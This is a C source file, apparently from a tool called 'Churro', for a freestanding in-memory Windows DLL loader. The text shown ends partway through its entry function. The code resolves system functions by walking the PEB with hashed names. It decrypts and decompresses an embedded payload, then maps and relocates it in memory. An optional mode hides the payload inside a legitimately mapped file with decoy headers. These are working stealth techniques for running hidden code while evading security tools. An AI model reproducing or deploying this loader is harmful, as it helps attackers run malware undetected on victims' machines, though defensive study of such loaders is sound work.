//go:build ignore

/*
 * Churro's freestanding, in-process Windows DLL loader.
 *
 * The build target is ELF so all three architectures can use genuinely
 * PC-relative code. Calls into Windows retain the Windows ABI explicitly.
 * No C runtime or imported functions are linked into this image.
 */
#include <stddef.h>
#include <stdint.h>

#if defined(__x86_64__)
#define WINCALL __attribute__((ms_abi))
#define ENTRY_ABI WINCALL
#define TARGET_MACHINE 0x8664
#define IS_64 1
#elif defined(__i386__)
#define WINCALL __attribute__((stdcall))
#define ENTRY_ABI __attribute__((cdecl, force_align_arg_pointer))
#define TARGET_MACHINE 0x014c
#define IS_64 0
#elif defined(__aarch64__)
#define WINCALL
#define ENTRY_ABI
#define TARGET_MACHINE 0xaa64
#define IS_64 1
#else
#error Unsupported architecture
#endif

typedef uint8_t u8;
typedef uint16_t u16;
typedef uint32_t u32;
typedef uint64_t u64;
typedef uintptr_t uptr;
typedef int32_t i32;
typedef int64_t i64;

enum {
  OK = 0, BAD_CONFIG = 1, BOOTSTRAP = 2, BAD_PE = 3, ALLOCATION = 4,
  RELOCATION = 5, IMPORTS = 6, PROTECTION = 7, UNWIND = 8, TLS = 9,
  DLL_INIT = 10, EXPORT = 11, COMPRESSION = 12
};
enum { PAGE_NOACCESS = 1, PAGE_READONLY = 2, PAGE_READWRITE = 4,
       PAGE_EXECUTE = 16, PAGE_EXECUTE_READ = 32,
       PAGE_EXECUTE_READWRITE = 64, PAGE_EXECUTE_WRITECOPY = 128, MEM_COMMIT_RESERVE = 0x3000,
       MEM_RELEASE = 0x8000, MAX_IMAGE = 0x20000000, MAX_MODULES = 4096,
       SECTION_ALL_ACCESS = 0x000f001f, SEC_IMAGE = 0x1000000, SEC_COMMIT = 0x8000000,
       GENERIC_READ = 0x80000000, OPEN_EXISTING = 3, DECODER_SIZE = 4096 };

struct config {
  u8 magic[8];
  u32 version, flags, packed_len, raw_len, export_rva, reserved;
  u64 hash_iv;
  u8 key[16], counter[16];
  u64 decode_len;
  u64 hashes[17];
  u8 path[260], reserved3[4];
};
_Static_assert(sizeof(struct config) == 480, "config layout");
#ifdef CHURRO_TEST
#define CONFIG_ATTRIBUTES
#define START_ATTRIBUTES
#else
#define CONFIG_ATTRIBUTES __attribute__((section(".churro_config"), used, aligned(1)))
#define START_ATTRIBUTES __attribute__((section(".text.churro_start"), used, visibility("hidden")))
#endif
/* volatile prevents the compiler from substituting unpatched initial values. */
static const volatile struct config config CONFIG_ATTRIBUTES = {
      {'C','H','U','R','R','O','0','1'}, 2, 0, 0, 0, 0, 0,
      0, {0}, {0}, 0, {0}, {0}, {0}
    };
/* The linker defines an incomplete array immediately after config. Do not
 * derive this pointer by stepping past the fixed-size config C object: LLVM
 * can treat subsequent reads as out-of-bounds and delete the entire decoder. */
extern u8 churro_payload[] __attribute__((visibility("hidden")));

struct ansi_string { u16 length, capacity; char *buffer; };
struct unicode_string { u16 length, capacity; u16 *buffer; };
typedef i32 (WINCALL *ldr_load_fn)(u16 *, u32 *, struct unicode_string *, void **);
typedef i32 (WINCALL *ldr_proc_fn)(void *, struct ansi_string *, u32, void **);
typedef i32 (WINCALL *ldr_unload_fn)(void *);
typedef void *(WINCALL *alloc_fn)(void *, size_t, u32, u32);
typedef i32 (WINCALL *free_fn)(void *, size_t, u32);
typedef i32 (WINCALL *protect_fn)(void *, size_t, u32, u32 *);
typedef i32 (WINCALL *protect_native_fn)(void *, void **, size_t *, u32, u32 *);
typedef i32 (WINCALL *flush_fn)(void *, const void *, size_t);
typedef u8 (WINCALL *add_table_fn)(void *, u32, u64);
typedef u8 (WINCALL *delete_table_fn)(void *);
typedef i32 (WINCALL *create_section_fn)(void **, u32, void *, i64 *, u32, u32, void *);
typedef i32 (WINCALL *map_view_fn)(void *, void *, void **, uptr, size_t, void *, size_t *, u32, u32, u32);
typedef i32 (WINCALL *unmap_view_fn)(void *, void *);
typedef void *(WINCALL *create_file_fn)(const u16 *, u32, u32, void *, u32, u32, void *);
typedef i32 (WINCALL *close_fn)(void *);
typedef i32 (WINCALL *dllmain_fn)(void *, u32, void *);
typedef void (WINCALL *tls_fn)(void *, u32, void *);
typedef void (ENTRY_ABI *export_fn)(void);

struct api {
  ldr_load_fn load;
  ldr_proc_fn proc;
  ldr_unload_fn unload;
  alloc_fn alloc;
  free_fn free;
  protect_fn protect;
  protect_native_fn protect_native;
  flush_fn flush;
  add_table_fn add_table;
  delete_table_fn delete_table;
  create_section_fn create_section;
  map_view_fn map_view;
  unmap_view_fn unmap_view;
  create_file_fn create_file;
  close_fn close;
  void *kernel_ref;
};

/* Compilers can emit these calls even with -ffreestanding. */
void *memcpy(void *d, const void *s, size_t n) {
  u8 *dst = d; const u8 *src = s;
  for (size_t i = 0; i < n; ++i) dst[i] = src[i];
  return d;
}
void *memset(void *d, int c, size_t n) {
  u8 *dst = d;
  for (size_t i = 0; i < n; ++i) dst[i] = (u8)c;
  return d;
}

static u16 read16(const volatile void *p) {
  const volatile u8 *v = p; return (u16)v[0] | ((u16)v[1] << 8);
}
static u32 read32(const volatile void *p) {
  const volatile u8 *v = p;
  return (u32)v[0] | ((u32)v[1] << 8) | ((u32)v[2] << 16) | ((u32)v[3] << 24);
}
static u64 read64(const volatile void *p) {
  const volatile u8 *v = p; return (u64)read32(v) | ((u64)read32(v + 4) << 32);
}
static uptr readptr(const void *p) {
#if IS_64
  return (uptr)read64(p);
#else
  return (uptr)read32(p);
#endif
}
static void write32(void *p, u32 n) {
  u8 *v = p; for (u32 i = 0; i < 4; ++i) v[i] = (u8)(n >> (i * 8));
}
static void write64(void *p, u64 n) {
  u8 *v = p; write32(v, (u32)n); write32(v + 4, (u32)(n >> 32));
}
static void writeptr(void *p, uptr n) {
#if IS_64
  write64(p, n);
#else
  write32(p, n);
#endif
}
static int in_range(u32 off, u32 n, u32 size) { return off <= size && n <= size - off; }
static int string_len(const volatile u8 *b, u32 size, u32 off, u32 limit, u32 *length) {
  if (off >= size) return 0;
  for (u32 i = 0; i < limit && i < size - off; ++i) {
    if (!b[off + i]) { *length = i; return 1; }
  }
  return 0;
}
static u32 rotate_left(u32 v, u32 n) { return (v << n) | (v >> (32 - n)); }
static u32 rotate_right(u32 v, u32 n) { return (v >> n) | (v << (32 - n)); }
static u64 hash_cipher(const u8 *key, u64 input) {
  u32 k[4] = {read32(key), read32(key + 4), read32(key + 8), read32(key + 12)};
  u32 w0 = (u32)input, w1 = (u32)(input >> 32);
  for (u32 i = 0; i < 27; ++i) {
    w0 = (rotate_right(w0, 3) + w1) ^ k[0];
    w1 = rotate_left(w1, 13) ^ w0;
    u32 t = k[3];
    k[3] = (rotate_right(k[1], 3) + k[0]) ^ i;
    k[0] = rotate_left(k[0], 13) ^ k[3];
    k[1] = k[2]; k[2] = t;
  }
  return ((u64)w1 << 32) | w0;
}
static u64 name_hash(const u8 *name, int insensitive, u64 iv) {
  u8 block[16];
  u64 h = iv;
  u32 length = 0, pos = 0;
  for (;;) {
    u8 c = name[length];
    if (insensitive && c >= 'A' && c <= 'Z') c += 'a' - 'A';
    if (!c || length == 64) break;
    block[pos++] = c; ++length;
    if (pos == 16) { h ^= hash_cipher(block, h); pos = 0; }
  }
  for (u32 i = pos; i < 16; ++i) block[i] = 0;
  block[pos] = 0x80;
  if (pos >= 12) { h ^= hash_cipher(block, h); for (u32 i = 0; i < 16; ++i) block[i] = 0; }
  write32(block + 12, length * 8);
  return h ^ hash_cipher(block, h);
}

static void *get_peb(void) {
  void *p;
#if defined(__x86_64__)
  __asm__ volatile("movq %%gs:0x60,%0" : "=r"(p));
#elif defined(__i386__)
  __asm__ volatile("movl %%fs:0x30,%0" : "=r"(p));
#else
  /* Bind the platform register as an explicit input, without assigning to it.
   * The generator also reserves x18 in Zig's CPU feature set; -ffixed-x18
   * alone is overridden by Zig 0.17.1's default -reserve-x18 target feature. */
  register uptr teb __asm__("x18");
  __asm__ volatile("" : "=r"(teb));
  __asm__ volatile("ldr %0, [%1, #0x60]" : "=&r"(p) : "r"(teb) : "memory");
#endif
  return p;
}

/* Only used on trusted, already-loaded OS modules during bootstrapping. */
static int os_export_directory(u8 *base, u32 *size, u32 *rva, u32 *len) {
  if (read16(base) != 0x5a4d) return 0;
  u32 nt = read32(base + 0x3c);
  if (nt > 0x100000 || read32(base + nt) != 0x4550) return 0;
  u8 *opt = base + nt + 24;
  if (read16(opt) != (IS_64 ? 0x20b : 0x10b)) return 0;
  *size = read32(opt + 56);
  *rva = read32(opt + (IS_64 ? 112 : 96));
  *len = read32(opt + (IS_64 ? 116 : 100));
  return *rva && *len >= 40 && in_range(*rva, *len, *size);
}
static void *find_os_module(u64 wanted, u64 iv) {
  u8 *peb = get_peb();
  if (!peb) return 0;
  u8 *ldr = (u8 *)readptr(peb + (IS_64 ? 0x18 : 0x0c));
  if (!ldr) return 0;
  u8 *head = ldr + (IS_64 ? 0x20 : 0x14);
  u8 *node = (u8 *)readptr(head);
  for (u32 i = 0; node && node != head && i < 512; ++i) {
    u8 *base = (u8 *)readptr(node + (IS_64 ? 0x20 : 0x10));
    u32 size, rva, len, namelen;
    if (base && os_export_directory(base, &size, &rva, &len)) {
      u32 nrva = read32(base + rva + 12);
      if (string_len(base, size, nrva, 256, &namelen) &&
          name_hash(base + nrva, 1, iv) == wanted) return base;
    }
    node = (u8 *)readptr(node);
  }
  return 0;
}
static void *os_export(struct api *a, u8 *base, u64 wanted, u64 iv) {
  u32 size, rva, len;
  if (!os_export_directory(base, &size, &rva, &len)) return 0;
  const u8 *exp = base + rva;
  u32 funcs = read32(exp + 20), names = read32(exp + 24);
  u32 ft = read32(exp + 28), nt = read32(exp + 32), ot = read32(exp + 36);
  if (funcs > size / 4 || names > size / 4 ||
      !in_range(ft, funcs * 4, size) || !in_range(nt, names * 4, size) ||
      !in_range(ot, names * 2, size)) return 0;
  for (u32 i = 0; i < names; ++i) {
    u32 nrva = read32(base + nt + i * 4), namelen;
    if (!string_len(base, size, nrva, 65535, &namelen)) return 0;
    if (name_hash(base + nrva, 0, iv) != wanted) continue;
    u32 ordinal = read16(base + ot + i * 2);
    if (ordinal >= funcs) return 0;
    u32 address = read32(base + ft + ordinal * 4);
    if (!address || address >= size) return 0;
    if (address >= rva && address - rva < len) {
      if (!a || !a->proc) return 0;
      void *resolved = 0;
      if (a->proc(base, 0, read32(exp + 16) + ordinal, &resolved) < 0) return 0;
      return resolved;
    }
    return base + address;
  }
  return 0;
}
static void *get_proc(struct api *a, void *module, const char *name, u32 length, u32 ordinal) {
  struct ansi_string s;
  s.length = (u16)length; s.capacity = (u16)(length + 1); s.buffer = (char *)name;
  void *address = 0;
  if (a->proc(module, name ? &s : 0, ordinal, &address) < 0) return 0;
  return address;
}
static int utf16_from_utf8(const volatile u8 *name, u32 length, u16 *wide, u32 capacity, u32 *units) {
  u32 pos = 0, out = 0;
  while (pos < length) {
    u8 a = name[pos++];
    u32 cp = a, need = 0, minimum = 0;
    if (a >= 0xc2 && a <= 0xdf) { need = 1; minimum = 0x80; cp = a & 0x1f; }
    else if (a >= 0xe0 && a <= 0xef) { need = 2; minimum = 0x800; cp = a & 0x0f; }
    else if (a >= 0xf0 && a <= 0xf4) { need = 3; minimum = 0x10000; cp = a & 0x07; }
    else if (a >= 0x80) return 0;
    if (pos + need > length) return 0;
    for (u32 i = 0; i < need; ++i) {
      u8 c = name[pos++];
      if ((c & 0xc0) != 0x80) return 0;
      cp = (cp << 6) | (c & 0x3f);
    }
    if (cp < minimum || cp > 0x10ffff || (cp >= 0xd800 && cp <= 0xdfff)) return 0;
    if (cp == 0 && pos != length) return 0;
    if (cp < 0x10000) {
      if (out >= capacity) return 0;
      wide[out++] = (u16)cp;
    } else {
      if (out + 1 >= capacity) return 0;
      cp -= 0x10000;
      wide[out++] = (u16)(0xd800 + (cp >> 10));
      wide[out++] = (u16)(0xdc00 + (cp & 0x3ff));
    }
  }
  if (out >= capacity) return 0;
  wide[out] = 0; *units = out;
  return 1;
}
static void *load_module(struct api *a, const volatile u8 *name, u32 length) {
  u16 wide[512];
  u32 units;
  if (!length || !utf16_from_utf8(name, length, wide, 512, &units)) return 0;
  struct unicode_string s;
  s.length = (u16)(units * 2); s.capacity = (u16)((units + 1) * 2); s.buffer = wide;
  void *module = 0;
  if (a->load(0, 0, &s, &module) < 0) return 0;
  return module;
}
#define RESOLVE(a, module, field, type, index) \
  (a)->field = (type)os_export((a), (module), config.hashes[index], config.hash_iv)

static int bootstrap(struct api *a) {
  memset(a, 0, sizeof(*a));
  u8 *ntdll = find_os_module(config.hashes[0], config.hash_iv);
  if (!ntdll) return 0;
  a->load = (ldr_load_fn)os_export(0, ntdll, config.hashes[2], config.hash_iv);
  a->proc = (ldr_proc_fn)os_export(0, ntdll, config.hashes[3], config.hash_iv);
  a->unload = (ldr_unload_fn)os_export(0, ntdll, config.hashes[4], config.hash_iv);
  if (!a->load || !a->proc || !a->unload) return 0;
  void *kernel = find_os_module(config.hashes[1], config.hash_iv);
  if (!kernel) {
    kernel = load_module(a, (const u8 *)"kernel32.dll", 12);
    a->kernel_ref = kernel;
  }
  if (!kernel) return 0;
  RESOLVE(a, kernel, alloc, alloc_fn, 5);
  RESOLVE(a, kernel, free, free_fn, 6);
  RESOLVE(a, kernel, protect, protect_fn, 7);
  RESOLVE(a, kernel, flush, flush_fn, 8);
  RESOLVE(a, ntdll, create_section, create_section_fn, 11);
  RESOLVE(a, ntdll, map_view, map_view_fn, 12);
  RESOLVE(a, ntdll, unmap_view, unmap_view_fn, 13);
  RESOLVE(a, kernel, create_file, create_file_fn, 14);
  RESOLVE(a, kernel, close, close_fn, 15);
  a->protect_native = (protect_native_fn)os_export(a, ntdll, config.hashes[16], config.hash_iv);
#if IS_64
  RESOLVE(a, ntdll, add_table, add_table_fn, 9);
  RESOLVE(a, ntdll, delete_table, delete_table_fn, 10);
  if (!a->add_table || !a->delete_table) return 0;
#endif
  return a->alloc && a->free && a->protect && a->flush && a->create_section &&
         a->map_view && a->unmap_view && a->create_file && a->close && a->protect_native;
}

/* Bounded aPLib stream decoder. Token semantics follow the sibling projects'
 * internal/aplib/depack.go; no proprietary aPLib compressor code is embedded. */
struct bits { const u8 *src; u32 size, pos, tag, left; int failed; };
static u32 byte(struct bits *b) {
  if (b->pos == b->size) { b->failed = 1; return 0; }
  return b->src[b->pos++];
}
static u32 bit(struct bits *b) {
  if (!b->left) { b->tag = byte(b); b->left = 8; }
  u32 v = b->tag >> 7; b->tag = (b->tag << 1) & 255; --b->left;
  return v;
}
static u32 gamma(struct bits *b) {
  u32 n = 1;
  do {
    if (n >= 0x80000000u) { b->failed = 1; return 0; }
    n = (n << 1) | bit(b);
    if (b->failed) return 0;
  } while (bit(b));
  return n;
}
static int match(u8 *dst, u32 size, u32 *pos, u32 off, u32 len) {
  if (!off || off > *pos || len > size - *pos) return 0;
  for (u32 i = 0; i < len; ++i) { dst[*pos] = dst[*pos - off]; ++*pos; }
  return 1;
}
static int depack(const u8 *src, u32 size, u8 *dst, u32 length) {
  if (!size || !length) return 0;
  struct bits b = {src, size, 1, 0, 0, 0};
  u32 pos = 1, previous = 0, lwm = 0;
  dst[0] = src[0];
  while (!b.failed) {
    if (!bit(&b)) {
      u32 v = byte(&b);
      if (b.failed || pos == length) return 0;
      dst[pos++] = (u8)v; lwm = 0;
    } else if (!bit(&b)) {
      u32 off = gamma(&b), len;
      if (!lwm && off == 2) { off = previous; len = gamma(&b); }
      else {
        u32 bias = lwm ? 2 : 3;
        if (b.failed || off < bias || off - bias > 0xffffff) return 0;
        off = ((off - bias) << 8) | byte(&b); len = gamma(&b);
        u32 extra = (off >= 32000) + (off >= 1280) + (off < 128 ? 2 : 0);
        if (len > 0xffffffffu - extra) return 0;
        len += extra; previous = off;
      }
      if (b.failed || !match(dst, length, &pos, off, len)) return 0;
      lwm = 1;
    } else if (!bit(&b)) {
      u32 v = byte(&b), off = v >> 1;
      if (b.failed) return 0;
      if (!off) return pos == length && b.pos == size;
      if (!match(dst, length, &pos, off, 2 + (v & 1))) return 0;
      previous = off; lwm = 1;
    } else {
      u32 off = 0;
      for (u32 i = 0; i < 4; ++i) off = (off << 1) | bit(&b);
      if (b.failed || pos == length || off > pos) return 0;
      dst[pos] = off ? dst[pos - off] : 0; ++pos; lwm = 0;
    }
  }
  return 0;
}
static u32 crc32(const u8 *b, u32 len) {
  u32 crc = 0xffffffffu;
  for (u32 i = 0; i < len; ++i) {
    crc ^= b[i];
    for (u32 j = 0; j < 8; ++j) crc = (crc >> 1) ^ (0xedb88320u & (0u - (crc & 1)));
  }
  return ~crc;
}
static void payload_block(const volatile u8 *key, u8 *block) {
  u32 w[4] = {read32(block), read32(block + 4), read32(block + 8), read32(block + 12)};
  u32 k[4] = {read32(key), read32(key + 4), read32(key + 8), read32(key + 12)};
  for (u32 i = 0; i < 4; ++i) w[i] ^= k[i];
  for (u32 i = 0; i < 20; ++i) {
    w[0] += w[1]; w[1] = rotate_left(w[1], 4) ^ w[0];
    w[2] += w[3]; w[3] = rotate_left(w[3], 4) ^ w[2];
    w[2] += w[1]; w[0] = rotate_right(w[0], 16) + w[3];
    w[3] = rotate_left(w[3], 23) ^ w[0];
    w[1] = rotate_right(w[1], 22) ^ w[2]; w[2] = rotate_left(w[2], 11);
  }
  for (u32 i = 0; i < 4; ++i) write32(block + i * 4, w[i] ^ k[i]);
}
static void payload_crypt(const volatile u8 *key, const volatile u8 *initial, u8 *data, u32 length) {
  u8 counter[16], stream[16];
  for (u32 i = 0; i < 16; ++i) counter[i] = initial[i];
  while (length) {
    for (u32 i = 0; i < 16; ++i) stream[i] = counter[i];
    payload_block(key, stream);
    u32 n = length < 16 ? length : 16;
    for (u32 i = 0; i < n; ++i) { *data ^= stream[i]; ++data; }
    length -= n;
    for (u32 i = 16; i-- > 0;) if (++counter[i]) break;
  }
}
static int depack_ap32(const u8 *src, u32 size, u8 *dst, u32 length) {
  if (size < 24 || read32(src) != 0x32335041 || read32(src + 16) != length) return 0;
  u32 header = read32(src + 4), packed = read32(src + 8);
  if (header < 24 || header > size || packed != size - header ||
      crc32(src + header, packed) != read32(src + 12)) return 0;
  return depack(src + header, packed, dst, length) && crc32(dst, length) == read32(src + 20);
}

struct pe {
  const u8 *raw, *sections;
  u32 raw_size, image_size, headers, entry, section_count, directories;
  const u8 *data_dirs;
  u8 directory_storage[128];
  u64 preferred_base;
};
static int parse_pe(const u8 *raw, u32 len, struct pe *p) {
  if (len < 64 || read16(raw) != 0x5a4d) return 0;
  u32 nt = read32(raw + 0x3c);
  if (!in_range(nt, 24, len) || read32(raw + nt) != 0x4550 ||
      read16(raw + nt + 4) != TARGET_MACHINE || !(read16(raw + nt + 22) & 0x2000)) return 0;
  u32 count = read16(raw + nt + 6), optlen = read16(raw + nt + 20), optoff = nt + 24;
  u32 diroff = IS_64 ? 112 : 96;
  if (!count || count > 96 || !in_range(optoff, optlen, len) || optlen < diroff ||
      !in_range(optoff + optlen, count * 40, len)) return 0;
  const u8 *opt = raw + optoff;
  if (read16(opt) != (IS_64 ? 0x20b : 0x10b)) return 0;
  u32 size = read32(opt + 56), headers = read32(opt + 60), align = read32(opt + 32);
  u32 ndirs = read32(opt + diroff - 4);
  if (!size || size > MAX_IMAGE || (size & 4095) || align < 4096 || (align & (align - 1)) ||
      !headers || headers > len || headers > size || optoff + optlen + count * 40 > headers ||
      ndirs > 16 || ndirs > (optlen - diroff) / 8) return 0;
  const u8 *sections = raw + optoff + optlen;
  for (u32 i = 0; i < count; ++i) {
    const u8 *s = sections + i * 40;
    u32 virt = read32(s + 8), rva = read32(s + 12), nraw = read32(s + 16), off = read32(s + 20);
    u32 span = virt > nraw ? virt : nraw;
    if ((rva & (align - 1)) || rva < headers || !in_range(rva, span, size) ||
        (nraw && !in_range(off, nraw, len))) return 0;
    for (u32 j = 0; j < i; ++j) {
      const u8 *s2 = sections + j * 40;
      u32 v2 = read32(s2 + 8), r2 = read32(s2 + 12), n2 = read32(s2 + 16);
      if (n2 > v2) v2 = n2;
      if (span && v2 && rva < r2 + v2 && r2 < rva + span) return 0;
    }
  }
  p->raw = raw; p->raw_size = len; p->sections = sections; p->section_count = count;
  p->image_size = size; p->headers = headers; p->entry = read32(opt + 16);
  p->preferred_base = IS_64 ? read64(opt + 24) : read32(opt + 28);
  memset(p->directory_storage, 0, sizeof(p->directory_storage));
  memcpy(p->directory_storage, opt + diroff, ndirs * 8);
  p->data_dirs = p->directory_storage; p->directories = ndirs;
  if (p->entry >= size) return 0;
  /* Managed images and hybrid ARM64EC/ARM64X images are not this format. */
  if (read32(p->data_dirs + 14 * 8) || read32(p->data_dirs + 14 * 8 + 4)) return 0;
  for (u32 i = 0; i < 16; ++i) {
    if (i == 4) continue; /* certificate directory addresses the file */
    u32 rva = read32(p->data_dirs + i * 8), n = read32(p->data_dirs + i * 8 + 4);
    if ((!rva && n) || (rva && !n && i != 8) || (rva && !in_range(rva, n, size))) return 0;
  }
  return 1;
}
static int executable(const struct pe *p, u32 rva) {
  for (u32 i = 0; i < p->section_count; ++i) {
    const u8 *s = p->sections + i * 40;
    u32 off = read32(s + 12), len = read32(s + 8), raw = read32(s + 16);
    if (raw > len) len = raw;
    if (rva >= off && rva - off < len) return !!(read32(s + 36) & 0x20000000u);
  }
  return 0;
}
static int relocations(u8 *image, const struct pe *p) {
  uptr delta = (uptr)image - (uptr)p->preferred_base;
  if (!delta) return 1;
  u32 rva = read32(p->data_dirs + 5 * 8), len = read32(p->data_dirs + 5 * 8 + 4);
  if (!rva || !len) return 0;
  u32 pos = 0;
  while (pos < len) {
    if (len - pos < 8) return 0;
    u32 page = read32(image + rva + pos), block = read32(image + rva + pos + 4);
    if (block < 8 || (block & 1) || block > len - pos || page >= p->image_size) return 0;
    for (u32 i = 8; i < block; i += 2) {
      u32 item = read16(image + rva + pos + i), type = item >> 12, offset = item & 4095;
      if (!type) continue;
      if (page > 0xffffffffu - offset) return 0;
      u32 at = page + offset;
      if (IS_64 && type == 10) {
        if (!in_range(at, 8, p->image_size)) return 0;
        write64(image + at, read64(image + at) + delta);
      } else if (!IS_64 && type == 3) {
        if (!in_range(at, 4, p->image_size)) return 0;
        write32(image + at, read32(image + at) + (u32)delta);
      } else return 0;
    }
    pos += block;
  }
  return 1;
}
static int import_thunks(struct api *a, u8 *image, u32 size, void *module, u32 lookup, u32 iat) {
  for (u32 i = 0; i < size / sizeof(uptr); ++i) {
    if (!in_range(lookup, sizeof(uptr), size) || !in_range(iat, sizeof(uptr), size)) return 0;
    uptr value = readptr(image + lookup);
    if (!value) return 1;
    void *proc;
    if (value & ((uptr)1 << (sizeof(uptr) * 8 - 1))) {
      if ((value & ~((uptr)1 << (sizeof(uptr) * 8 - 1))) > 65535) return 0;
      proc = get_proc(a, module, 0, 0, (u32)value & 65535);
    } else {
      if (value > 0xffffffffu || !in_range((u32)value, 3, size)) return 0;
      u32 len;
      if (!string_len(image, size, (u32)value + 2, 65535, &len) || !len) return 0;
      proc = get_proc(a, module, (char *)image + value + 2, len, 0);
    }
    if (!proc) return 0;
    writeptr(image + iat, (uptr)proc);
    lookup += sizeof(uptr); iat += sizeof(uptr);
  }
  return 0;
}
static int imports(struct api *a, u8 *image, const struct pe *p, void **modules, u32 *count, int delay) {
  u32 index = delay ? 13 : 1, step = delay ? 32 : 20;
  u32 rva = read32(p->data_dirs + index * 8), size = read32(p->data_dirs + index * 8 + 4);
  if (!rva) return 1;
  for (u32 pos = 0; pos <= size && size - pos >= step; pos += step) {
    u8 *d = image + rva + pos;
    u32 name = read32(d + (delay ? 4 : 12));
    u32 iat = read32(d + (delay ? 12 : 16)), lookup = read32(d + (delay ? 16 : 0));
    if (!name && !iat && !lookup) {
      for (u32 i = 0; i < step; ++i) if (d[i]) return 0;
      return 1;
    }
    if (!name || !iat || *count >= MAX_MODULES || (delay && read32(d) != 1)) return 0;
    if (!lookup) lookup = iat;
    u32 len;
    if (!string_len(image, p->image_size, name, 512, &len)) return 0;
    void *module = load_module(a, image + name, len);
    if (!module) return 0;
    modules[(*count)++] = module;
    if (!import_thunks(a, image, p->image_size, module, lookup, iat)) return 0;
    if (delay && read32(d + 8)) {
      u32 slot = read32(d + 8);
      if (!in_range(slot, sizeof(uptr), p->image_size)) return 0;
      writeptr(image + slot, (uptr)module);
    }
  }
  return 0;
}
static i32 protect_view(struct api *a, u8 *base, size_t size, u32 protection) {
  u32 old;
  return a->protect_native((void *)(uptr)-1, (void **)&base, &size, protection, &old);
}
static u32 protect_image(struct api *a, u8 *image, const struct pe *p) {
  if (protect_view(a, image, p->image_size, PAGE_NOACCESS) < 0) return PROTECTION;
  if (protect_view(a, image, p->headers, PAGE_READONLY) < 0) return PROTECTION;
  for (u32 i = 0; i < p->section_count; ++i) {
    const u8 *s = p->sections + i * 40;
    u32 rva = read32(s + 12), len = read32(s + 8), raw = read32(s + 16), flags = read32(s + 36);
    if (raw > len) len = raw;
    if (!len) continue;
    if (i + 1 < p->section_count) len = read32(s + 40 + 12) - rva;
    else len = p->image_size - rva;
    u32 protection;
    if (flags & 0x20000000u) protection = (flags & 0x80000000u) ? PAGE_EXECUTE_READWRITE :
                                             (flags & 0x40000000u) ? PAGE_EXECUTE_READ : PAGE_EXECUTE;
    else protection = (flags & 0x80000000u) ? PAGE_READWRITE :
                           (flags & 0x40000000u) ? PAGE_READONLY : PAGE_NOACCESS;
    if (protect_view(a, image + rva, len, protection) < 0) return PROTECTION;
  }
  return a->flush((void *)(uptr)-1, image, p->image_size) ? 0 : PROTECTION;
}
static int section_image(struct api *a, const struct pe *p, void **section, u8 **image, u8 **decoy_headers) {
  void *file = 0;
  i64 size = p->image_size, *sizep = &size;
  u32 protection = PAGE_EXECUTE_READWRITE, flags = SEC_COMMIT;
  if (config.flags & 8) {
    u16 path[260];
    u32 path_len, units;
    if (!string_len(config.path, sizeof(config.path), 0, sizeof(config.path), &path_len) ||
        !utf16_from_utf8(config.path, path_len, path, 260, &units)) return 0;
    file = a->create_file(path, GENERIC_READ, 1, 0, OPEN_EXISTING, 0, 0);
    if (!file || file == (void *)(uptr)-1) return 0;
    sizep = 0; protection = PAGE_READONLY; flags = SEC_IMAGE;
  }
  i32 status = a->create_section(section, SECTION_ALL_ACCESS, 0, sizep, protection, flags, file);
  if (file) a->close(file);
  if (status < 0 || !*section) return 0;
  size_t view = 0;
  status = a->map_view(*section, (void *)(uptr)-1, (void **)image, 0, 0, 0, &view, 1, 0,
                       (config.flags & 8) ? PAGE_READWRITE : PAGE_EXECUTE_READWRITE);
  if (status < 0 || view < p->image_size) return 0;
  if (config.flags & 8) {
    u32 old;
    if (!a->protect(*image, view, PAGE_READWRITE, &old)) return 0;
    if (config.flags & 4) {
      *decoy_headers = a->alloc(0, p->headers, MEM_COMMIT_RESERVE, PAGE_READWRITE);
      if (!*decoy_headers) return 0;
      memcpy(*decoy_headers, *image, p->headers);
    }
    memset(*image, 0, p->image_size);
  }
  return 1;
}
static int tls_callbacks(u8 *image, const struct pe *p) {
  u32 rva = read32(p->data_dirs + 9 * 8), len = read32(p->data_dirs + 9 * 8 + 4);
  if (!rva) return 1;
  if (len < (IS_64 ? 40u : 24u)) return 0;
  uptr callbacks = readptr(image + rva + sizeof(uptr) * 3);
  if (!callbacks) return 1;
  if (callbacks < (uptr)image || callbacks - (uptr)image >= p->image_size) return 0;
  u32 offset = (u32)(callbacks - (uptr)image);
  for (u32 i = 0; i < 1024; ++i, offset += sizeof(uptr)) {
    if (!in_range(offset, sizeof(uptr), p->image_size)) return 0;
    uptr address = readptr(image + offset);
    if (!address) return 1;
    if (address < (uptr)image || address - (uptr)image >= p->image_size ||
        !executable(p, (u32)(address - (uptr)image))) return 0;
    ((tls_fn)address)(image, 1, 0);
  }
  return 0;
}

START_ATTRIBUTES
u32 ENTRY_ABI churro_start(void) {
  if (config.magic[0] != 'C' || config.magic[1] != 'H' || config.magic[2] != 'U' ||
      config.magic[3] != 'R' || config.magic[4] != 'R' || config.magic[5] != 'O' ||
      config.magic[6] != '0' || config.magic[7] != '1' || config.version != 2 ||
      config.flags > 31 || config.reserved || read32(config.reserved3) || !config.packed_len || !config.raw_len ||
      config.packed_len > MAX_IMAGE || config.raw_len > MAX_IMAGE ||
      (!(config.flags & 1) && config.packed_len != config.raw_len) ||
      ((config.flags & 2) && (config.decode_len < 480 || config.decode_len > MAX_IMAGE)) ||
      (!(config.flags & 2) && config.decode_len) || ((config.flags & 8) && (config.flags & 16)) ||
      ((config.flags & 24) && !config.path[0])) return BAD_CONFIG;
  struct api a;
  if (!bootstrap(&a)) {
    if (a.kernel_ref && a.unload) a.unload(a.kernel_ref);
    return BOOTSTRAP;
  }
  const u8 *raw = churro_payload;
  if (config.flags & 2) payload_crypt(config.key, config.counter, (u8 *)raw, config.packed_len);
  u8 *unpacked = 0, *image = 0, *decoy_headers = 0;
  void **modules = 0;
  void *function_table = 0, *section = 0, *native_module = 0;
  u32 count = 0, status = OK, raw_len = config.raw_len;
  struct pe p;
  if (config.flags & 2) {
    u32 old;
    if (!a.protect((void *)raw, config.packed_len, PAGE_READONLY, &old)) { status = PROTECTION; goto done; }
    if (!a.protect((u8 *)churro_start - DECODER_SIZE, DECODER_SIZE + (size_t)config.decode_len, PAGE_EXECUTE_READ, &old)) {
      status = PROTECTION; goto done;
    }
    if (!a.flush((void *)(uptr)-1, (const void *)churro_start, (size_t)config.decode_len)) {
      status = PROTECTION; goto done;
    }
  }
  if (config.flags & 1) {
    unpacked = a.alloc(0, raw_len, MEM_COMMIT_RESERVE, PAGE_READWRITE);
    if (!unpacked) { status = ALLOCATION; goto done; }
    if (!depack_ap32(raw, config.packed_len, unpacked, raw_len)) { status = COMPRESSION; goto done; }
    raw = unpacked;
  }
